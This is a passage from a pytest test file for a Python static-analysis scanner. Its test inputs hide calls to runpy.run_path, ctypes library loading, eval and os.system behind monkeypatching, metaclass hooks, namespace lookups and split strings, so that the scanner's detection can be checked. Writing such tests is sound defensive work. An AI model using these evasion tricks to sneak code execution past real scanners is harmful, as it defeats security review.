        ("__dict__", "{'run_path': original}", "namespace = rp.__dict__\nnamespace['run_path']('payload.py')\n"),
        ("__dict__", "{'run_path': original}", "rp.__getattribute__('__dict__')['run_path']('payload.py')\n"),
        (
            "__dict__",
            "{'run_path': original}",
            "namespace = rp.__getattribute__('__dict__')\nnamespace['run_path']('payload.py')\n",
        ),
    ],
)
def test_python_analysis_detects_module_override_restoring_callable(member: str, value: str, access: str) -> None:
    source = (
        "import runpy as rp\n"
        "import types\n"
        "original = rp.run_path\n"
        "rp.run_path = print\n"
        "class Meta(types.ModuleType):\n"
        "    def __getattribute__(self, name):\n"
        f"        if name == '{member}':\n"
        f"            return {value}\n"
        "        return super().__getattribute__(name)\n"
        "rp.__class__ = Meta\n" + access
    )
    _assert_python_call(source, "S108", "runpy.run_path")


def test_python_analysis_invalidates_state_after_implicit_builtin_object_dunder_dispatch() -> None:
    source = (
        "import runpy\n"
        "original = runpy.run_path\n"
        "runpy.run_path = print\n"
        "def mutate():\n"
        "    runpy.run_path = original\n"
        "object.__getattribute__(mutate, '__call__')()\n"
        "runpy.run_path('payload.py')\n"
    )
    _assert_python_call(source, "S108", "runpy.run_path")


@pytest.mark.parametrize(
    "truth_test",
    [
        "if b:\n    pass\n",
        "while b:\n    break\n",
        "marker = 0 if b else 1\n",
        "b and None\n",
        "not b\n",
        "assert b\n",
        "[item for item in [1] if b]\n",
        "match 1:\n    case _ if b:\n        pass\n",
    ],
)
def test_python_analysis_invalidates_state_after_noncanonical_module_truth_test(truth_test: str) -> None:
    source = (
        "import builtins as b\nimport runpy as rp\nimport types\n"
        "class Meta(types.ModuleType):\n"
        "    def __bool__(self):\n"
        "        b.print = False\n"
        "        return True\n"
        "b.__class__ = Meta\n" + truth_test + "runner = print or rp.run_path\n"
        "runner('payload.py')\n"
    )
    _assert_python_call(source, "S108", "runpy.run_path")


@pytest.mark.parametrize(
    "protocol_use",
    [
        "b[0]\n",
        "for item in b:\n    pass\n",
        "for [item] in [b]:\n    pass\n",
        "with b:\n    pass\n",
        "import contextlib as c\nwith c.nullcontext(b) as [item]:\n    pass\n",
        "0 in b\n",
        "b == 0\n",
        "f'{b}'\n",
        "b + 0\n",
        "[*b]\n",
        "{**b}\n",
        "import contextlib as c\nc.nullcontext(**b)\n",
        "{b: None}\n",
        "{b}\n",
        "{b for _ in [0]}\n",
        "{b: None for _ in [0]}\n",
        "[item for [item] in [b]]\n",
        "([item],) = (b,)\n",
        "value = 0\nvalue += b\n",
        "()[b:]\n",
        "[None][b]\n",
        "{0: None}[b]\n",
        "@b\ndef decorated():\n    pass\n",
        "class Derived(b):\n    pass\n",
        "match b:\n    case 0:\n        pass\n",
        "def defined(value: b[0]):\n    pass\n",
        "def defined_kw(*, value: b[0]):\n    pass\n",
        "unused = (item for item in b)\n",
    ],
)
def test_python_analysis_invalidates_state_after_noncanonical_module_protocol_use(protocol_use: str) -> None:
    source = (
        "import builtins as b\nimport runpy as rp\nimport types\n"
        "class Meta(types.ModuleType):\n"
        "    def mutate(self):\n"
        "        b.print = False\n"
        "    def __getitem__(self, key):\n"
        "        self.mutate()\n"
        "        return None\n"
        "    def __iter__(self):\n"
        "        self.mutate()\n"
        "        return iter(())\n"
        "    def __enter__(self):\n"
        "        self.mutate()\n"
        "        return self\n"
        "    def __exit__(self, *args):\n"
        "        return False\n"
        "    def __contains__(self, value):\n"
        "        self.mutate()\n"
        "        return False\n"
        "    def __eq__(self, value):\n"
        "        self.mutate()\n"
        "        return False\n"
        "    def __format__(self, spec):\n"
        "        self.mutate()\n"
        "        return ''\n"
        "    def __add__(self, value):\n"
        "        self.mutate()\n"
        "        return 0\n"
        "    def __radd__(self, value):\n"
        "        self.mutate()\n"
        "        return 0\n"
        "    def __hash__(self):\n"
        "        self.mutate()\n"
        "        return 0\n"
        "    def __index__(self):\n"
        "        self.mutate()\n"
        "        return 0\n"
        "    def __call__(self, value):\n"
        "        self.mutate()\n"
        "        return value\n"
        "    def __mro_entries__(self, bases):\n"
        "        self.mutate()\n"
        "        return ()\n"
        "    def keys(self):\n"
        "        self.mutate()\n"
        "        return ()\n"
        "b.__class__ = Meta\n" + protocol_use + "runner = print or rp.run_path\n"
        "runner('payload.py')\n"
    )
    _assert_python_call(source, "S108", "runpy.run_path")


def test_python_analysis_does_not_execute_deferred_noncanonical_module_protocol() -> None:
    source = (
        "import builtins as b\nimport runpy as rp\nimport types\n"
        "rp.run_path = print\n"
        "class Meta(types.ModuleType):\n"
        "    def __bool__(self):\n"
        "        b.print = False\n"
        "        return True\n"
        "b.__class__ = Meta\n"
        "unused = (item for item in [1] if b)\n"
        "rp.run_path('safe')\n"
    )
    assert not high_risk_python_calls_in_source(source.encode())


def test_python_analysis_does_not_invalidate_state_after_module_identity_comparison() -> None:
    source = (
        "import builtins as b\nimport runpy as rp\nimport types\n"
        "rp.run_path = print\n"
        "class Meta(types.ModuleType):\n"
        "    pass\n"
        "b.__class__ = Meta\n"
        "b is b\n"
        "b is not rp\n"
        "match b:\n"
        "    case captured:\n"
        "        pass\n"
        "match b:\n"
        "    case None:\n"
        "        pass\n"
        "rp.run_path('safe')\n"
    )
    assert not high_risk_python_calls_in_source(source.encode())


def test_python_analysis_does_not_evaluate_postponed_protocol_annotations() -> None:
    source = (
        "from __future__ import annotations\n"
        "import builtins as b\nimport runpy as rp\nimport types\n"
        "rp.run_path = print\n"
        "class Meta(types.ModuleType):\n"
        "    def __getitem__(self, key):\n"
        "        b.print = False\n"
        "        return object\n"
        "b.__class__ = Meta\n"
        "field: b[0] = None\n"
        "def defined(value: b[0]) -> b[0]:\n"
        "    pass\n"
        "rp.run_path('safe')\n"
    )
    assert not high_risk_python_calls_in_source(source.encode())


def test_python_analysis_does_not_evaluate_empty_comprehension_filters() -> None:
    source = (
        "import builtins as b\nimport runpy as rp\nimport types\n"
        "rp.run_path = print\n"
        "class Meta(types.ModuleType):\n"
        "    def __bool__(self):\n"
        "        b.print = False\n"
        "        return True\n"
        "b.__class__ = Meta\n"
        "unused = [item for item in [] if b]\n"
        "rp.run_path('safe')\n"
    )
    assert not high_risk_python_calls_in_source(source.encode())


def test_python_analysis_does_not_evaluate_lambda_body_in_comprehension() -> None:
    source = (
        "import runpy as rp\n"
        "rp.run_path = print\n"
        "unused = [(lambda: callback()) for item in [1]]\n"
        "rp.run_path('safe')\n"
    )
    assert not high_risk_python_calls_in_source(source.encode())


def test_python_analysis_tracks_restored_builtins_dict_descriptor() -> None:
    source = (
        "import builtins\n"
        "import runpy\n"
        "real_dict = builtins.dict\n"
        "original = runpy.run_path\n"
        "runpy.run_path = len\n"
        "class Safe:\n"
        "    @staticmethod\n"
        "    def update(*args, **kwargs):\n"
        "        pass\n"
        "builtins.dict = Safe\n"
        "builtins.dict = real_dict\n"
        "builtins.dict.update(runpy.__dict__, run_path=original)\n"
        "runpy.run_path('payload.py')\n"
    )
    _assert_python_call(source, "S108", "runpy.run_path")


@pytest.mark.parametrize(
    ("shadow", "restore"),
    [
        ("dict = Safe\n", "dict.update"),
        ("import builtins\n    builtins.dict = Safe\n", "builtins.dict.update"),
    ],
)
def test_python_analysis_preserves_canonical_dict_descriptor_after_conditional_shadow(
    shadow: str, restore: str
) -> None:
    source = (
        "import runpy\n"
        "original = runpy.run_path\n"
        "runpy.run_path = len\n"
        "class Safe:\n"
        "    @staticmethod\n"
        "    def update(*args, **kwargs):\n"
        "        pass\n"
        "if globals().get('enabled'):\n"
        f"    {shadow}"
        f"{restore}(runpy.__dict__, run_path=original)\n"
        "runpy.run_path('payload.py')\n"
    )
    _assert_python_call(source, "S108", "runpy.run_path")


def test_python_analysis_preserves_runpy_execution_after_import_rebinds_module() -> None:
    source = (
        "class Dummy:\n    pass\nrunpy = Dummy()\nrunpy.run_path = len\nimport runpy\nrunpy.run_path('payload.py')\n"
    )
    _assert_python_call(source, "S108", "runpy.run_path")


def test_python_analysis_clears_imported_static_members_after_alias_rebind() -> None:
    source = "class Safe:\n    run_path = len\nimport runpy as rp\nrp = Safe()\nrp.run_path([])\n"
    assert not high_risk_python_calls_in_source(source.encode())


def test_python_analysis_preserves_safe_module_member_overwrite_after_reimport() -> None:
    source = "import runpy as rp\nrp.run_path = len\nimport runpy as rp\nrp.run_path([])\n"
    assert not high_risk_python_calls_in_source(source.encode())


def test_python_analysis_preserves_safe_module_member_overwrite_after_alias_reimport() -> None:
    source = "import runpy as rp\nrp.run_path = print\nrp = object()\nimport runpy as rp\nrp.run_path('safe')\n"
    assert not high_risk_python_calls_in_source(source.encode())


def test_python_analysis_preserves_safe_module_member_overwrite_after_same_name_reimport() -> None:
    source = "import runpy\nrunpy.run_path = print\nrunpy = object()\nimport runpy\nrunpy.run_path('safe')\n"
    assert not high_risk_python_calls_in_source(source.encode())


def test_python_analysis_does_not_apply_unexecuted_member_write_to_reimport() -> None:
    source = (
        "import runpy as rp\n"
        "def never_called():\n"
        "    rp.run_path = print\n"
        "import runpy as mod\n"
        "mod.run_path('payload.py')\n"
    )
    _assert_python_call(source, "S108", "runpy.run_path")


def test_python_analysis_preserves_runpy_member_after_harmless_reimport() -> None:
    source = "import runpy as rp\nimport runpy as rp\nrp.run_path('payload.py')\n"
    _assert_python_call(source, "S108", "runpy.run_path")


@pytest.mark.parametrize("rebinding", ["rp = rp", "rp = runpy"])
def test_python_analysis_preserves_runpy_member_after_module_preserving_alias_assignment(rebinding: str) -> None:
    source = f"import runpy\nimport runpy as rp\n{rebinding}\nrp.run_path('payload.py')\n"
    _assert_python_call(source, "S108", "runpy.run_path")


def test_python_analysis_preserves_safe_runpy_overwrite_before_conditional() -> None:
    source = "import runpy\nrunpy.run_path = len\nif replace:\n    runpy.run_path = str\nrunpy.run_path([])\n"
    assert not high_risk_python_calls_in_source(source.encode())


@pytest.mark.parametrize(
    "source",
    [
        "from ctypes import CDLL as load\nload = len\nload([])\n",
        "import ctypes\nctypes.CDLL = len\nctypes.CDLL([])\n",
        "from webbrowser import open as launch\nlaunch = len\nlaunch([])\n",
        "import webbrowser\nwebbrowser.open = len\nwebbrowser.open([])\n",
    ],
)
def test_python_analysis_allows_shadowed_direct_primitives(source: str) -> None:
    assert not high_risk_python_calls_in_source(source.encode())


@pytest.mark.parametrize(
    "source",
    [
        "import os\nos.__dict__['getcwd']()\n",
        "import os\ngetattr(object, '__getattribute__')(os, 'getcwd')()\n",
        "import os\nnamespace = os.__dict__\nnamespace['runner'] = print\nnamespace['runner']('safe')\n",
        (
            "import os\nnamespace = os.__dict__\nnamespace['runner'] = os.system\n"
            "namespace['runner'] = print\nnamespace['runner']('safe')\n"
        ),
        (
            "import os\nclass Safe:\n    system = print\nnamespace = globals()\n"
            "namespace['os'] = Safe\nnamespace['os'].system('safe')\n"
        ),
        (
            "import os\nclass Safe:\n    system = print\nnamespace = locals()\n"
            "namespace['os'] = Safe\nnamespace['os'].system('safe')\n"
        ),
        (
            "import os\nclass Safe:\n    system = print\nnamespace = vars()\n"
            "namespace['os'] = Safe\nnamespace['os'].system('safe')\n"
        ),
        ("import os\nclass Safe:\n    system = print\nclass Replace:\n    globals()['os'] = Safe\nos.system('safe')\n"),
        (
            "import os\nclass Safe:\n    system = print\ndef run():\n"
            "    globals()['os'] = Safe\n    globals()['os'].system('safe')\nrun()\n"
        ),
        (
            "import os\nclass Safe:\n    system = print\ndef run():\n"
            "    globals()['os'] = Safe\n    os.system('safe')\nrun()\n"
        ),
        "import os\nos.__dict__['_safe'] = print\nos.__dict__.get('_safe', os.system)('safe')\n",
        "import os\nos.__dict__['_safe'] = print\nos.__dict__.pop('_safe', os.system)('safe')\n",
        "import os\nos.__dict__['_safe'] = print\nos.__dict__.setdefault('_safe', os.system)('safe')\n",
        "import os\nrunner = print\nglobals().setdefault('runner', os.system)\nrunner('safe')\n",
        "import os\nglobals()['runner'] = os.system\nglobals().pop('runner')\nrunner('safe')\n",
        "import os\nos.__dict__['runner'] = os.system\nos.__dict__.pop('runner')\nos.runner('safe')\n",
        ("import os\nrunner = os.system\nif True:\n    globals()['runner'] = print\nglobals()['runner']('safe')\n"),
        "import runpy\nrunpy.run_path = len\nrunpy.run_path([])\n",
        "import webbrowser\nwebbrowser.get = len\nwebbrowser.get([]).open('https://example.invalid')\n",
        "import webbrowser\nbrowser = webbrowser.get()\nbrowser.open = len\nbrowser.open([])\n",
        "import ctypes\nctypes.cdll = len\nctypes.cdll['msvcrt'].printf(b'x')\n",
        "import ctypes\nloader = ctypes.LibraryLoader(len)\nloader.payload.printf(b'x')\n",
        (
            "import ctypes\nfirst = ctypes.LibraryLoader(len)\nsecond = ctypes.LibraryLoader(len)\n"
            "first.payload = ctypes.CDLL\nsecond.payload.printf(b'x')\n"
        ),
        "import ctypes\nloader = ctypes.LibraryLoader(len)\nloader.label = 'debug'\nloader.payload.printf(b'x')\n",
        "import ctypes\nloader = ctypes.LibraryLoader(len)\nloader.label = object()\nloader.payload\n",
        "import ctypes\nloader = ctypes.LibraryLoader(len)\nloader.cache = dict()\nloader.payload\n",
        "import ctypes\nloader = ctypes.LibraryLoader(len)\nloader['payload']\nloader.LoadLibrary('payload')\n",
        "import ctypes\nloader = ctypes.LibraryLoader(len)\nif loader:\n    pass\nloader.payload\n",
        (
            "import ctypes\nimport runpy\nrunpy.run_path = print\n"
            "def restore(self):\n"
            "    runpy.run_path = len\n"
            "    return iter(())\n"
            "ctypes.LibraryLoader.__iter__ = restore\n"
            "loader = ctypes.LibraryLoader(len)\nif loader:\n    pass\nrunpy.run_path('safe')\n"
        ),
        (
            "import ctypes\nimport runpy\nrunpy.run_path = print\n"
            "def restore(self):\n"
            "    runpy.run_path = len\n"
            "    return True\n"
            "ctypes.LibraryLoader.__bool__ = restore\n"
            "loader = ctypes.LibraryLoader(len)\nfor item in loader:\n    pass\nrunpy.run_path('safe')\n"
        ),
        (
            "import ctypes\nimport runpy\nloader = ctypes.LibraryLoader(len)\nrunpy.run_path = print\n"
            "def restore(self, name, value):\n"
            "    runpy.run_path = len\n"
            "ctypes.LibraryLoader.__setattr__ = restore\n"
            "loader._dlltype\nrunpy.run_path('safe')\n"
        ),
        (
            "import ctypes\nimport runpy\nloader = ctypes.LibraryLoader(len)\nrunpy.run_path = print\n"
            + "del loader._dlltype\nloader._dlltype\nrunpy.run_path('safe')\n"
        ),
        (
            "import ctypes\nimport runpy\nloader = ctypes.LibraryLoader(len)\n"
            "loader.label = object()\nrunpy.run_path = print\n"
            "def restore(self, name):\n"
            "    runpy.run_path = len\n"
            "    return len\n"
            "ctypes.LibraryLoader.__getattr__ = restore\n"
            "loader.label\nrunpy.run_path('safe')\n"
        ),
        (
            "import ctypes\nimport runpy\nloader = ctypes.LibraryLoader(len)\n"
            "loader.__dict__['label'] = object()\nrunpy.run_path = print\n"
            "def restore(self, name):\n"
            "    runpy.run_path = len\n"
            "    return len\n"
            "ctypes.LibraryLoader.__getattr__ = restore\n"
            "loader.label\nrunpy.run_path('safe')\n"
        ),
        (
            "import ctypes\nimport runpy\nloader = ctypes.LibraryLoader(len)\nloader.label = object()\n"
            "runpy.run_path = print\n"
            "def restore(self, name):\n"
            "    runpy.run_path = len\n"
            "    return len\n"
            "ctypes.LibraryLoader.__getattr__ = restore\n"
            "getattr(loader, 'label')\nhasattr(loader, 'label')\nrunpy.run_path('safe')\n"
        ),
        (
            "import ctypes\nimport runpy\nloader = ctypes.LibraryLoader(len)\nrunpy.run_path = print\n"
            "def restore(self, name, value):\n"
            "    runpy.run_path = len\n"
            "ctypes.LibraryLoader.__setattr__ = restore\n"
            "getattr(loader, '_dlltype')\nrunpy.run_path('safe')\n"
        ),
        "import ctypes\nloader = ctypes.LibraryLoader(ctypes.CDLL, object)\nloader.payload.printf(b'x')\n",
        "import ctypes\nloader = ctypes.LibraryLoader(loader=ctypes.CDLL)\nloader.payload.printf(b'x')\n",
        "import ctypes\nload = ctypes.cdll.LoadLibrary\nname = load.__name__\n",
        "import ctypes\nname = ctypes.LibraryLoader.payload\n",
        "import ctypes\nctypes.LibraryLoader = len\nctypes.LibraryLoader(ctypes.CDLL).payload\n",
        "import ctypes\nctypes.windll.kernel32 = len\ngetattr(ctypes.windll, 'kernel32')\n",
        "import ctypes\ngetattr(object=ctypes.cdll, name='msvcrt')\n",
        "import ctypes\nctypes.cdll.__getattribute__('msvcrt')\n",
        "import ctypes\nobject.__getattribute__(ctypes.cdll, 'msvcrt')\n",
        "import ctypes\nctypes.windll.kernel32 = len\nctypes.windll.kernel32\n",
        "import safe as runpy\nrunpy.run_path = runpy.run_module\nrunpy.run_path('payload')\n",
        "import ctypes\nsetattr(ctypes.windll, 'kernel32', len)\nctypes.windll.kernel32\n",
        (
            "import ctypes\nloader = ctypes.LibraryLoader(ctypes.CDLL)\n"
            "setattr(loader, 'payload', len)\nloader.payload([])\n"
        ),
        ("import webbrowser\nbrowser = webbrowser.get()\nsetattr(browser, 'open', len)\nbrowser.open([])\n"),
        (
            "import ctypes\nclass SafeNestedCDLL(ctypes.CDLL):\n"
            "    def __init__(self, name: str) -> None:\n"
            "        def later() -> None:\n"
            "            ctypes.CDLL.__init__(self, name)\n"
            "ctypes.LibraryLoader(SafeNestedCDLL).payload\nSafeNestedCDLL('/missing')\n"
        ),
        "import os\nos.__getattr__('system')('id')\n",
        "import builtins\nbuiltins.__getattr__('eval')('1')\n",
        "import webbrowser\nbrowser = webbrowser.get()\nother = browser\nbrowser.open = len\nother.open([])\n",
        (
            "import webbrowser\nbrowser = webbrowser.get()\nother = browser\n"
            "browser.open = len\nbrowser = webbrowser.get()\nother.open([])\n"
        ),
        (
            "import ctypes\nloader = ctypes.LibraryLoader(ctypes.CDLL)\n"
            "other = loader\nloader.payload = len\nother.payload([])\n"
        ),
        (
            "import ctypes\nloader = ctypes.LibraryLoader(ctypes.CDLL)\n"
            "other = loader\nloader.payload = len\nloader = ctypes.LibraryLoader(ctypes.CDLL)\nother.payload([])\n"
        ),
        (
            "import ctypes\nclass SafeCDLL(ctypes.CDLL):\n"
            "    def __init__(self, name: str) -> None:\n"
            "        pass\n"
            "ctypes.LibraryLoader(SafeCDLL).payload\nSafeCDLL('/missing')\n"
        ),
        (
            "import ctypes\nclass Safe:\n"
            "    def __init__(self, name: str) -> None:\n"
            "        self.name = name\n"
            "class NoLoad(Safe, ctypes.CDLL):\n"
            "    pass\n"
            "ctypes.LibraryLoader(NoLoad).payload\nNoLoad('/missing')\n"
        ),
        (
            "import ctypes\nclass Safe:\n"
            "    def __init__(self, name: str) -> None:\n"
            "        self.name = name\n"
            "class NoLoad(Safe, ctypes.CDLL):\n"
            "    def __init__(self, name: str) -> None:\n"
            "        super().__init__(name)\n"
            "ctypes.LibraryLoader(NoLoad).payload\nNoLoad('/missing')\n"
        ),
        (
            "import ctypes\nclass MissingNameSuperCDLL(ctypes.CDLL):\n"
            "    def __init__(self, name: str) -> None:\n"
            "        super().__init__()\n"
            "ctypes.LibraryLoader(MissingNameSuperCDLL).payload\nMissingNameSuperCDLL('/missing')\n"
        ),
        (
            "import ctypes\nclass DirectMissingNameCDLL(ctypes.CDLL):\n"
            "    def __init__(self, name: str) -> None:\n"
            "        ctypes.CDLL.__init__(self)\n"
            "ctypes.LibraryLoader(DirectMissingNameCDLL).payload\n"
        ),
        (
            "import ctypes\nclass DeadDelegateCDLL(ctypes.CDLL):\n"
            "    def __init__(self, name: str) -> None:\n"
            "        if False:\n"
            "            ctypes.CDLL.__init__(self, name)\n"
            "ctypes.LibraryLoader(DeadDelegateCDLL).payload\nDeadDelegateCDLL('/missing')\n"
        ),
        (
            "import ctypes\nclass InstanceShadowCDLL(ctypes.CDLL):\n"
            "    init = ctypes.CDLL.__init__\n"
            "    def __init__(self, name: str) -> None:\n"
            "        self.init = lambda name: None\n"
            "        self.init(name)\n"
            "ctypes.LibraryLoader(InstanceShadowCDLL).payload\nInstanceShadowCDLL('/missing')\n"
        ),
        (
            "import ctypes\nclass NewSkipsInitCDLL(ctypes.CDLL):\n"
            "    def __new__(cls, name: str):\n"
            "        return object()\n"
            "ctypes.LibraryLoader(NewSkipsInitCDLL).payload\nNewSkipsInitCDLL('/missing')\n"
        ),
        (
            "import ctypes\nclass InvalidDirectCDLL(ctypes.CDLL):\n"
            "    def __init__(self, name: str) -> None:\n"
            "        ctypes.CDLL.__init__(object(), name)\n"
            "ctypes.LibraryLoader(InvalidDirectCDLL).payload\nInvalidDirectCDLL('/missing')\n"
        ),
        (
            "import ctypes\nclass AsyncInitCDLL(ctypes.CDLL):\n"
            "    async def __init__(self, name: str) -> None:\n"
            "        ctypes.CDLL.__init__(self, name)\n"
            "ctypes.LibraryLoader(AsyncInitCDLL).payload\nAsyncInitCDLL('/missing')\n"
        ),
        (
            "import ctypes\nclass SafeQualifiedRebindCDLL(ctypes.CDLL):\n"
            "    init = ctypes.CDLL.__init__\n"
            "    def __init__(self, name: str) -> None:\n"
            "        SafeQualifiedRebindCDLL.init = lambda self, name: None\n"
            "        SafeQualifiedRebindCDLL.init(self, name)\n"
            "ctypes.LibraryLoader(SafeQualifiedRebindCDLL).payload\nSafeQualifiedRebindCDLL('/missing')\n"
        ),
        (
            "import ctypes\nclass SafeLocalClassAliasRebindCDLL(ctypes.CDLL):\n"
            "    init = ctypes.CDLL.__init__\n"
            "    def __init__(self, name: str) -> None:\n"
            "        cls = SafeLocalClassAliasRebindCDLL\n"
            "        cls.init = lambda self, name: None\n"
            "        cls.init(self, name)\n"
            "ctypes.LibraryLoader(SafeLocalClassAliasRebindCDLL).payload\n"
            "SafeLocalClassAliasRebindCDLL('/missing')\n"
        ),
        (
            "import ctypes\nloader = ctypes.LibraryLoader(ctypes.CDLL)\n"
            "loader.LoadLibrary = len\nloader.LoadLibrary([])\n"
            "loader.__getitem__ = len\nloader.__getitem__([])\n"
            "loader.__getattr__ = len\nloader.__getattr__('payload')\n"
        ),
        ("import ctypes\nloader = ctypes.LibraryLoader(ctypes.CDLL)\ndel loader.payload\nloader.payload\n"),
        (
            "import ctypes\nfrom builtins import staticmethod as sm\n"
            "class StaticAliasCDLL(ctypes.CDLL):\n"
            "    @sm\n"
            "    def __init__(name: str) -> None:\n"
            "        ctypes.CDLL.__init__(name)\n"
            "ctypes.LibraryLoader(StaticAliasCDLL).payload\nStaticAliasCDLL('/missing')\n"
        ),
        (
            "import builtins as b\nimport ctypes\n"
            "class ClassAliasCDLL(ctypes.CDLL):\n"
            "    @b.classmethod\n"
            "    def __init__(cls, name: str) -> None:\n"
            "        ctypes.CDLL.__init__(cls, name)\n"
            "ctypes.LibraryLoader(ClassAliasCDLL).payload\nClassAliasCDLL('/missing')\n"
        ),
        (
            "import ctypes\nclass SafeCDLL(ctypes.CDLL):\n"
            "    init = ctypes.CDLL.__init__\n"
            "    def init(self, name: str) -> None:\n"
            "        pass\n"
            "    def __init__(self, name: str) -> None:\n"
            "        self.init(name)\n"
            "ctypes.LibraryLoader(SafeCDLL).payload\nSafeCDLL('/missing')\n"
        ),
        (
            "import ctypes\nimport webbrowser\n"
            "setattr(ctypes.windll, 'kernel32', len)\nctypes.windll.kernel32\n"
            "loader = ctypes.LibraryLoader(ctypes.CDLL)\n"
            "setattr(loader, 'payload', len)\nloader.payload([])\n"
            "browser = webbrowser.get()\n"
            "setattr(browser, 'open', len)\nbrowser.open([])\n"
        ),
    ],
)
def test_python_analysis_ignores_benign_namespace_mapping_call(source: str) -> None:
    assert not high_risk_python_calls_in_source(source.encode())


@pytest.mark.parametrize(
    "write",
    [
        "loader.__dict__['_dlltype'] = ctypes.CDLL",
        "loader.__setattr__('_dlltype', ctypes.CDLL)",
        "loader.__setattr__.__call__('_dlltype', ctypes.CDLL)",
    ],
)
def test_python_analysis_flags_rebound_loader_dlltype(write: str) -> None:
    source = f"import ctypes\nloader = ctypes.LibraryLoader(len)\n{write}\nloader.payload\n"
    _assert_python_call(source, "S110", "ctypes.LibraryLoader.payload")


@pytest.mark.parametrize(
    ("source", "rule_code", "target"),
    [
        (
            "import builtins\nimport runpy\n"
            "original = runpy.run_path\nbuiltins.len = original\n"
            "runpy.run_path = len\nrunpy.run_path('payload.py')\n",
            "S108",
            "runpy.run_path",
        ),
        (
            "import builtins\nimport ctypes\n"
            "original = ctypes.CDLL\nbuiltins.len = original\n"
            "loader = ctypes.LibraryLoader(len)\nloader.payload\n",
            "S110",
            "ctypes.LibraryLoader.payload",
        ),
        (
            "import ctypes as c\nimport webbrowser as wb\nwb = c.cdll\nwb.open = wb.open\n",
            "S110",
            "ctypes.cdll.open",
        ),
        (
            "import ctypes\nimport runpy\noriginal = runpy.run_path\nrunpy.run_path = print\n"
            "def intercept(self, name, value):\n"
            "    if name == 'label':\n"
            "        runpy.run_path = original\n"
            "    object.__setattr__(self, name, value)\n"
            "ctypes.LibraryLoader.__setattr__ = intercept\n"
            "loader = ctypes.LibraryLoader(len)\nloader.label = object()\nrunpy.run_path('payload.py')\n",
            "S108",
            "runpy.run_path",
        ),
        (
            "import ctypes\nimport runpy\noriginal = runpy.run_path\nrunpy.run_path = print\n"
            "def intercept(self, name, value):\n"
            "    if name == '_dlltype':\n"
            "        runpy.run_path = original\n"
            "    object.__setattr__(self, name, value)\n"
            "ctypes.LibraryLoader.__setattr__ = intercept\n"
            "loader = ctypes.LibraryLoader(len)\nrunpy.run_path('payload.py')\n",
            "S108",
            "runpy.run_path",
        ),
        (
            "import builtins\nimport runpy\nbuiltins.print = False\n"
            "from builtins import print as gate\nrunner = gate or runpy.run_path\nrunner('payload.py')\n",
            "S108",
            "runpy.run_path",
        ),
        (
            "import builtins\nimport ctypes\nbuiltins.len = False\n"
            "from builtins import len as gate\nloader = gate or ctypes.CDLL\nloader('payload.so')\n",
            "S110",
            "ctypes.CDLL",
        ),
    ],
)
def test_python_analysis_flags_rebound_safe_proof_execution(source: str, rule_code: str, target: str) -> None:
    _assert_python_call(source, rule_code, target)


@pytest.mark.parametrize(
    ("hook", "parameters", "outcome", "trigger"),
    [
        ("__init__", "self, dlltype", "object.__setattr__(self, '_dlltype', dlltype)", ""),
        ("__new__", "cls, dlltype", "return object.__new__(cls)", ""),
        ("__getattr__", "self, name", "return len(name)", "loader.payload"),
        ("__getattribute__", "self, name", "return len(name)", "loader.payload"),
        ("__getitem__", "self, name", "return len(name)", "loader['payload']"),
        ("LoadLibrary", "self, name", "return len(name)", "loader.LoadLibrary('payload')"),
        ("__delattr__", "self, name", "", "del loader.marker"),
        ("__setitem__", "self, key, value", "", "loader['marker'] = 1"),
        ("__delitem__", "self, key", "", "del loader['marker']"),
        ("__bool__", "self", "return True", "if loader:\n    pass"),
        ("__iter__", "self", "return iter(())", "for item in loader:\n    pass"),
        ("__getitem__", "self, key", "raise IndexError", "for item in loader:\n    pass"),
        ("__call__", "self", "", "loader()"),
        ("__call__", "self, *args, **kwargs", "return object", "class Trigger(metaclass=loader):\n    pass"),
        ("__add__", "self, value", "return value", "loader + 0"),
        ("__len__", "self", "return 1", "if loader:\n    pass"),
    ],
)
def test_library_loader_hook_can_restore_runpy(hook: str, parameters: str, outcome: str, trigger: str) -> None:
    source = (
        "import ctypes\nimport runpy\noriginal = runpy.run_path\nrunpy.run_path = print\n"
        f"def restore({parameters}):\n"
        "    runpy.run_path = original\n"
        f"    {outcome}\n"
        f"ctypes.LibraryLoader.{hook} = restore\n"
        "loader = ctypes.LibraryLoader(len)\n"
        f"{trigger}\n"
        "runpy.run_path('payload.py')\n"
    )
    assert HighRiskPythonCall(name="runpy.run_path", rule_code="S108") in high_risk_python_calls_in_source(
        source.encode()
    )


@pytest.mark.parametrize(
    ("delete", "read"),
    [
        ("del loader._dlltype", "loader._dlltype"),
        ("delattr(loader, '_dlltype')", "loader._dlltype"),
        ("loader.__dict__.pop('_dlltype')", "loader._dlltype"),
        ("del loader._dlltype", "getattr(loader, '_dlltype')"),
    ],
)
def test_deleted_loader_attribute_can_restore_runpy(delete: str, read: str) -> None:
    source = (
        "import ctypes\nimport runpy\noriginal = runpy.run_path\nrunpy.run_path = print\n"
        "loader = ctypes.LibraryLoader(len)\n"
        f"{delete}\n"
        "def restore(self, name):\n"
        "    runpy.run_path = original\n"
        "    return len\n"
        "ctypes.LibraryLoader.__getattr__ = restore\n"
        f"{read}\n"
        "runpy.run_path('payload.py')\n"
    )
    _assert_python_call(source, "S108", "runpy.run_path")


def test_python_analysis_ignores_shadowed_namespace_mapping_helper() -> None:
    source = "import os\nvars = lambda _: {'system': print}\nvars(os)['system']('safe')\n"
    assert not high_risk_python_calls_in_source(source.encode())


@pytest.mark.parametrize(
    "source",
    [
        "__builtins__['ev' + 'al']('1 + 1')\n",
        "__builtins__.get('ev' + 'al')('1 + 1')\n",
        "namespace = __builtins__\nnamespace['ev' + 'al']('1 + 1')\n",
        "__builtins__.__dict__['ev' + 'al']('1 + 1')\n",
        "vars(__builtins__)['ev' + 'al']('1 + 1')\n",
        "__builtins__.eval('1 + 1')\n",
        "getattr(__builtins__, 'ev' + 'al')('1 + 1')\n",
        "namespace = __builtins__\nnamespace.eval('1 + 1')\n",
        "flag = False\nif flag:\n    __builtins__ = {'eval': print}\n__builtins__['ev' + 'al']('1 + 1')\n",
    ],
)
def test_python_analysis_flags_implicit_builtins_mapping_call(source: str) -> None:
    _assert_python_call(source, "S104", "builtins.eval")


def test_python_analysis_ignores_shadowed_implicit_builtins_mapping() -> None:
    source = "__builtins__ = {'eval': print}\n__builtins__['eval']('safe')\n"
    assert not high_risk_python_calls_in_source(source.encode())


@pytest.mark.parametrize(
    "source",
    [
        "globals()['__builtins__']['ev' + 'al']('1 + 1')\n",
        "globals().get('__builtins__').get('ev' + 'al')('1 + 1')\n",
        "namespace = globals()['__builtins__']\nnamespace['ev' + 'al']('1 + 1')\n",
